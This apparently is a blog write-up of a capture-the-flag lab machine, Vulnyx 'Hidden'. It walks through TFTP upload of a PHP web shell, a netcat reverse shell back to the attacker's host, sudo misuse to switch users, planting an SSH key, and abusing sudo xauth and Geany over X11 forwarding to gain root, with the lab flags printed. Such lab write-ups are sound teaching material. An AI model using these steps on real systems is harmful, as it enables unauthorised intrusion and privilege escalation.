---
date: 2024-11-10T21:04:04+08:00
title : 'Vulnyx-Hidden'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sU --top-ports 25 192.168.31.112 -sV -o nmapscan/nmap_udp
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-10 08:08 EST
Nmap scan report for hidden (192.168.31.112)
Host is up (0.00055s latency).

PORT      STATE         SERVICE      VERSION
69/udp    open|filtered tftp
MAC Address: 08:00:27:EC:DE:D0 (Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.112/ --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,zip
```

啥也没有

```text
$ tftp 192.168.31.112 69
tftp> put 1.php
tftp> quit

$ curl http://192.168.31.112/shell.php
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.112] 33266
Linux MiWiFi-RD04-srv 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64 GNU/Linux
 14:24:40 up 19 min,  0 users,  load average: 0.00, 0.54, 1.00
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$ python3 -c 'import pty; pty.spawn("/bin/bash")'

sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for www-data on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on MiWiFi-RD04-srv:
    (satan) NOPASSWD: /usr/bin/dash

www-data@MiWiFi-RD04-srv:/$ sudo -u satan dash
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
$ id
uid=1000(satan) gid=1000(satan) groups=1000(satan)
$ bash

satan@MiWiFi-RD04-srv:~$ cat user.txt
2cf56996ccb702cd415d40ed9cdbb93c

satan@MiWiFi-RD04-srv:/$ ssh-keygen
satan@MiWiFi-RD04-srv:~/.ssh$ mv id_rsa.pub authorized_keys
satan@MiWiFi-RD04-srv:~/.ssh$ cat id_rsa
$ ssh -i id_rsa satan@192.168.31.112
```

Linux 本身是没有图形化界面的，所谓的图形化界面系统只不过中 Linux 下的应用程序。这一点和 Windows 不一样。Windows 从 Windows 95 开始，图形界面就直接在系统内核中实现了，是操作系统不可或缺的一部分。Linux 的图形化界面，底层都是基于 X 协议。

X11 中的 X 指的就是 X 协议；11 指的是采用 X 协议的第 11 个版本。

X11-forwarding 说的简单明白点就是：可以通过一个支持 X Server 的 SSH 客户端，例如：MobaXterm。 连接到远程 Linux 服务器，可以在本地通过 MobaXterm 运行操作一个远程 Linux 服务器上有图形界面的程序。

这里的意思就是支持图形化程序显示

```text
satan@hidden:~$ sudo -l
Matching Defaults entries for satan on hidden:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User satan may run the following commands on hidden:
    (ALL : ALL) NOPASSWD: /usr/bin/geany, /usr/bin/xauth


satan@hidden:~$ cat /etc/ssh/ssh_config

# This is the ssh client system-wide configuration file.  See
# ssh_config(5) for more information.  This file provides defaults for
# users, and the values can be changed in per-user configuration files
# or on the command line.

# Configuration data is parsed as follows:
#  1. command line options
#  2. user-specific file
#  3. system-wide file
# Any configuration value is only changed the first time it is set.
# Thus, host-specific definitions should be at the beginning of the
# configuration file, and defaults at the end.

# Site-wide defaults for some commonly used options.  For a comprehensive
# list of available options, their meanings and defaults, please see the
# ssh_config(5) man page.

Include /etc/ssh/ssh_config.d/*.conf

Host *
#   ForwardAgent no
#   ForwardX11 no
#   ForwardX11Trusted yes
#   PasswordAuthentication yes
#   HostbasedAuthentication no
#   GSSAPIAuthentication no
#   GSSAPIDelegateCredentials no
#   GSSAPIKeyExchange no
#   GSSAPITrustDNS no
#   BatchMode no
#   CheckHostIP yes
#   AddressFamily any
#   ConnectTimeout 0
#   StrictHostKeyChecking ask
#   IdentityFile ~/.ssh/id_rsa
#   IdentityFile ~/.ssh/id_dsa
#   IdentityFile ~/.ssh/id_ecdsa
#   IdentityFile ~/.ssh/id_ed25519
#   Port 22
#   Ciphers aes128-ctr,aes192-ctr,aes256-ctr,aes128-cbc,3des-cbc
#   MACs hmac-md5,hmac-sha1,umac-64@openssh.com
#   EscapeChar ~
#   Tunnel no
#   TunnelDevice any:any
#   PermitLocalCommand no
#   VisualHostKey no
#   ProxyCommand ssh -q -W %h:%p gateway.example.com
#   RekeyLimit 1G 1h
#   UserKnownHostsFile ~/.ssh/known_hosts.d/%k
    SendEnv LANG LC_*
    HashKnownHosts yes
    GSSAPIAuthentication yes
```

Geany是一个小巧的使用GTK+2开发的跨平台的开源集成开发环境，以GPL许可证分发源代码，是免费的自由软件。

xauth命令来自英文词组“X authority”的缩写，其功能是用于管理X服务器的访问授权，能够显示和编辑用于连接X

服务器的认证信息。

```text
https://www.linuxcool.com/xauth

satan@hidden:~$ cat /etc/ssh/sshd_config |grep 11
X11Forwarding yes
#X11DisplayOffset 10
#X11UseLocalhost yes
#       X11Forwarding no
```

使用-X 启用X协议

```text
$ ssh -X -i id_rsa satan@192.168.31.112
```

能够启动一个图形化界面

```text
satan@hidden:~$ ls -la
total 36
drwx------ 4 satan satan 4096 nov 11 06:22 .
drwxr-xr-x 3 root  root  4096 abr 30  2023 ..
lrwxrwxrwx 1 root  root     9 abr 23  2023 .bash_history -> /dev/null
-rw------- 1 satan satan  220 ene 15  2023 .bash_logout
-rw------- 1 satan satan 3526 ene 15  2023 .bashrc
drwx------ 3 satan satan 4096 nov 11 06:23 .config
-rw------- 1 satan satan  807 ene 15  2023 .profile
drwx------ 2 satan satan 4096 nov 10 14:37 .ssh
-r-------- 1 satan satan   33 abr 30  2023 user.txt
-rw------- 1 satan satan   52 nov 11 06:22 .Xauthority
satan@hidden:~$ xauth list
hidden/unix:10  MIT-MAGIC-COOKIE-1  1ea80ac9e8c83a002a6313a7002500c7
```

给root用户也添加X认证

```text
satan@hidden:~$ sudo xauth list
xauth:  file /root/.Xauthority does not exist
satan@hidden:~$ sudo xauth add hidden/unix:10  MIT-MAGIC-COOKIE-1  1ea80ac9e8c83a002a6313a7002500c7
xauth:  file /root/.Xauthority does not exist
satan@hidden:~$ sudo xauth list
hidden/unix:10  MIT-MAGIC-COOKIE-1  1ea80ac9e8c83a002a6313a7002500c7

satan@hidden:~$ sudo geany
```

之后右键显示隐藏文件，发现有/root/.ssh

```text
$ ssh -i id_rsa root@192.168.31.112
Linux hidden 5.10.0-22-amd64 #1 SMP Debian 5.10.178-3 (2023-04-22) x86_64
Last login: Thu Jul 13 23:31:02 2023
root@hidden:~# id
uid=0(root) gid=0(root) grupos=0(root)
root@hidden:~# ls -la
total 48
drwx------  6 root root 4096 nov 11 06:27 .
drwxr-xr-x 18 root root 4096 abr 30  2023 ..
lrwxrwxrwx  1 root root    9 abr 23  2023 .bash_history -> /dev/null
-rw-------  1 root root 3526 ene 15  2023 .bashrc
drwx------  4 root root 4096 nov 11 06:29 .cache
drwx------  4 root root 4096 nov 11 06:29 .config
drw-------  3 root root 4096 ene 15  2023 .local
-rw-------  1 root root  161 jul  9  2019 .profile
-r--------  1 root root   33 abr 30  2023 .root.txt
-rw-r--r--  1 root root   66 abr 30  2023 .selected_editor
-rwxr-xr-x  1 root root   95 abr 30  2023 .service
drwx------  2 root root 4096 abr 30  2023 .ssh
-rw-------  1 root root   52 nov 11 06:27 .Xauthority

root@hidden:~# cat .root.txt
24f5fe7b1073be0a6f85159d22beaa7a
```
